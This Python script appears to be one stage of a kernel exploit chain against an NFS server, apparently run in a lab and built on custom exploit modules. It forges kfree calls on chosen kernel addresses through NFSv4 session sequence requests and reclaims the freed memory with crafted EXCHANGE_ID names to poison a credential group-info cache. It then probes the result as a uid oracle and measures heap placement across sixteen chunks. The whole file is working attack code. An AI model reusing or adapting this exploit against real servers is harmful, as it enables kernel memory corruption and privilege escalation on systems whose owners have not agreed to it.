#!/usr/bin/env python3
"""ORACLE-8 decisive run on the dense page from run3.
 A) poison one cache gi (kfree-by-principal + 8-byte EXCHANGE_ID name),
    prove the cache serves the fake, then oracle positive/negative.
 B) kfree 16 consecutive dense-page chunks, reclaim with 16 x 8-byte names,
    read the 128-byte window back and score placement order.
Unique-uid store creds everywhere (no over-release of the CRED_MARK uid)."""
import os,sys,struct,time
HOST="10.0.3.50"; PORT=2049
os.environ["TF_KC"]="1"; os.environ.setdefault("TF_QUIET","1")
sys.argv=[sys.argv[0],HOST,str(PORT),"endgame"]
sys.path.insert(0,"/home/lab/nfs2root/experiments")
import tf2_endgame2 as T, zf_exploit3 as Z, chain2 as C2
K=T.KCX
UB=int(os.environ.get("UB","202006")); WIN=int(os.environ.get("WIN","0xffff8af654f977c8"),0)
PAGE=WIN&~0xFFF
UIDS=[3000000]
def nxuid():
    UIDS[0]+=1; return UIDS[0]
_orig=Z.make_ident
def mk(index, tag=None, nslots=Z.SLOTS_PER_PAGE, ngids=Z.NGIDS):
    return Z.Ident(tag if tag is not None else "v%02d"%index,
                   Z.GID_BASE0+Z.GID_STRIDE*index, nslots=nslots, ngids=ngids, uid_base=UB)
Z.make_ident=mk
def un(a):
    try: raw=K.read(a,8)
    except Exception: return None
    return struct.unpack_from("<iI",raw,0)
def giish(a):
    v=un(a); return v is not None and 1<=v[0]<=30 and v[1]==0
def store(ch,sid,idx,tag,uid,ct,label):
    q=ch.seqid.get((sid,idx),1)
    for k in range(6):
        try: st=ch.cn.sequence(sid,(q+k)&0xFFFFFFFF,ct,idx,tag=tag,
                               cred=Z.cred_unix(uid,0,()),label=label)[0]
        except Exception as e: return None
        if st==Z.E_OK:
            ch.seqid[(sid,idx)]=(q+k+1)&0xFFFFFFFF; return st
        if st is None: return None
    return st
def kfree_addr(ch,sid,w,t,addr,label):
    off=ch.offmap.get((sid,w))
    if off is not None and not Z.copy_fits(off,Z.ARM_COPY): return None
    st=store(ch,sid,w,C2.build_forge(addr),nxuid(),1,label+"_f")
    if st!=Z.E_OK: return st
    return store(ch,sid,t,b"",nxuid(),0,label+"_k")
ch=T._new_chain(); ch.fill96(why="run4")
sid=T.build_victim(ch,None,index=93)
offmap,blob,info=T.wire_map(ch,sid); ch.map_offsets(sid,offmap); ot=info["anchor_off"]
print("victim ub=%d map=%d anchor=%#x win=%#x page_win_giish=%s"%(UB,len(offmap),ot,WIN,giish(WIN)),flush=True)
pairs=list(ch.pairs.get(sid,[]))
print("pairs",len(pairs),flush=True)
wire={}
for idx,oj in sorted(offmap.items(),key=lambda kv:kv[1]):
    if oj<=ot: continue
    r=T.parse_rec(blob or b"",ot,oj)
    if r and r["gi"] and r["flavor"]==1: wire[idx]=(r["gi"],r["uid"])
print("wire",len(wire),flush=True)
# ---- A: oracle target in a different page --------------------------------
tgt=[(i,g,u) for i,(g,u) in wire.items() if (g&~0xFFF)!=PAGE and un(g) and un(g)[1]==0]
if tgt:
    ti,A2,U2=tgt[0]; w,t=pairs[0]
    print("A2=%#x uid=%d usage=%s"%(A2,U2,un(A2)),flush=True)
    st=kfree_addr(ch,sid,w,t,A2,"freeA2")
    print("kfree(A2) store=%s"%st,flush=True)
    nm=struct.pack("<II",0x40000000,2)
    NM=Z.Transport(HOST,PORT,{},"o8nm",timeout=20)
    stx,ost=T.xid(NM,nm,label="nameA2")
    ra=K.read(A2,8) if un(A2) is not None else b""
    print("reclaim exact=%s raw=%s exch=%s"%(ra==nm,ra.hex(),ost),flush=True)
    if ra==nm:
        # request U2 on slot ti -> slot cred gi should be A2
        st2=store(ch,sid,ti,b"",U2,0,"recredit")
        sl=K.sess(sid)
        sa=K.q(sl+176+8*ti) if sl else None
        rr=Z.parse_slot_bytes(K.read(sa,C2.SLOT_SIZE)) if sa else None
        print("recredit st=%s slot gi=%s A2=%#x usage_now=%s"%(st2,hex(rr["gi"]) if rr else None,A2,un(A2)),flush=True)
        if rr and rr["gi"]==A2:
            pos,stp=T.oracle(ch,sid,w,t,A2,U2,0,(),"o8_pos")
            print("ORACLE G=A2 uid=%d -> %s (%s)"%(U2,pos,Z.status_name(stp)),flush=True)
            neg,stn=T.oracle(ch,sid,w,t,A2,U2+7,0,(),"o8_negU")
            print("ORACLE G=A2 uid=%d -> %s (%s)"%(U2+7,neg,Z.status_name(stn)),flush=True)
            B=next((g for i,(g,u) in wire.items() if g not in (A2,) and un(g) and un(g)[1]!=2),None)
            if B:
                n2,s2=T.oracle(ch,sid,w,t,B,U2,0,(),"o8_negG")
                print("ORACLE G=%#x uid=%d -> %s (%s)"%(B,U2,n2,Z.status_name(s2)),flush=True)
            T.rec("run4_oracle",A2=A2,U2=U2,pos=pos,negU=neg)
else:
    print("no oracle target outside the dense page",flush=True)
# ---- B: 16-chunk placement ----------------------------------------------
base=int(os.environ.get("WB","0"),0) or WIN
okc=all(giish(base+8*i) for i in range(16))
print("B window %#x all_giish=%s"%(base,okc),flush=True)
if okc:
    fr=[]
    for i in range(15,-1,-1):
        w,t=pairs[i%len(pairs)]
        fr.append((base+8*i,kfree_addr(ch,sid,w,t,base+8*i,"ord%d"%i)))
    print("freed",[(hex(a),s) for a,s in fr],flush=True)
    NM=Z.Transport(HOST,PORT,{},"o8ord",timeout=20)
    names=[struct.pack("<II",0x11110000+i,0xA000+i) for i in range(16)]
    for i,nm in enumerate(names): T.xid(NM,nm,label="ordn%d"%i)
    raw=K.read(base,0x80)
    got=[raw[8*i:8*i+8] for i in range(16)]
    ok=[got[i]==names[i] for i in range(16)]
    print("placement %s exact=%d/16"%("".join("1" if x else "0" for x in ok),sum(ok)),flush=True)
    print("got",[g.hex() for g in got],flush=True)
    T.rec("run4_order",base=base,exact=sum(ok),got=[g.hex() for g in got])
